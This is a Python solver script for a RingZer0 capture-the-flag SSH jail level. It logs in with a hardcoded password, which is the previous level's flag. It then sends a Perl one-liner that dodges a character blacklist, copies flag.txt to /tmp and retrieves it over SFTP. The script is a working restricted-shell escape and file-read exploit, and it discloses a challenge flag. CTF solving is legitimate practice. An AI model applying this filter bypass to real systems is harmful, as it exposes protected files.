#!/usr/bin/env python3
import os
import re
import sys
import time

import paramiko


HOST = "challenges.ringzer0ctf.com"
PORT = 10220
USER = "level3"
PASSWORD = "FLAG-a78i8TFD60z3825292rJ9JK12gIyVI5P"
FLAG_RE = re.compile(r"FLAG-[A-Za-z0-9_-]+")


def read_some(chan, seconds=1.0):
    end = time.time() + seconds
    chunks = []
    while time.time() < end:
        while chan.recv_ready():
            chunks.append(chan.recv(8192).decode("utf-8", "replace"))
            end = time.time() + 0.25
        time.sleep(0.05)
    return "".join(chunks)


def main():
    nonce = os.environ.get("VERIFY_NONCE", "NO_NONCE")
    remote_path = f"/tmp/j{int(time.time())}"
    payload = (
        "perl -e'open F,\"/home/level3/flag.txt\";"
        "$_=<F>;"
        f"open G,\">{remote_path}\";"
        "print G'"
    )
    if re.search(r"[bdksc]", payload):
        print(f"bad payload char in {payload!r}", file=sys.stderr)
        return 2

    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    client.connect(
        HOST,
        port=PORT,
        username=USER,
        password=PASSWORD,
        look_for_keys=False,
        allow_agent=False,
        timeout=20,
        auth_timeout=20,
        banner_timeout=20,
    )
    chan = client.invoke_shell(term="vt100", width=180, height=60)
    transcript = [f"NONCE={nonce}\n", read_some(chan, 2.0)]
    chan.send(payload + "\n")
    transcript.append(f"\n$ {payload}\n")
    transcript.append(read_some(chan, 2.0))
    chan.close()

    text = "".join(transcript)
    print(text)
    print(f"REMOTE_PATH={remote_path}")

    sftp = client.open_sftp()
    data = sftp.open(remote_path).read().decode("utf-8", "replace")
    try:
        sftp.remove(remote_path)
    except OSError:
        pass
    sftp.close()
    client.close()

    print(f"SFTP_READ={data!r}")
    match = FLAG_RE.search(data)
    if not match:
        return 1
    print(f"LEVEL3_FLAG={match.group(0)}")
    print(f"NONCE_ECHO={nonce}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
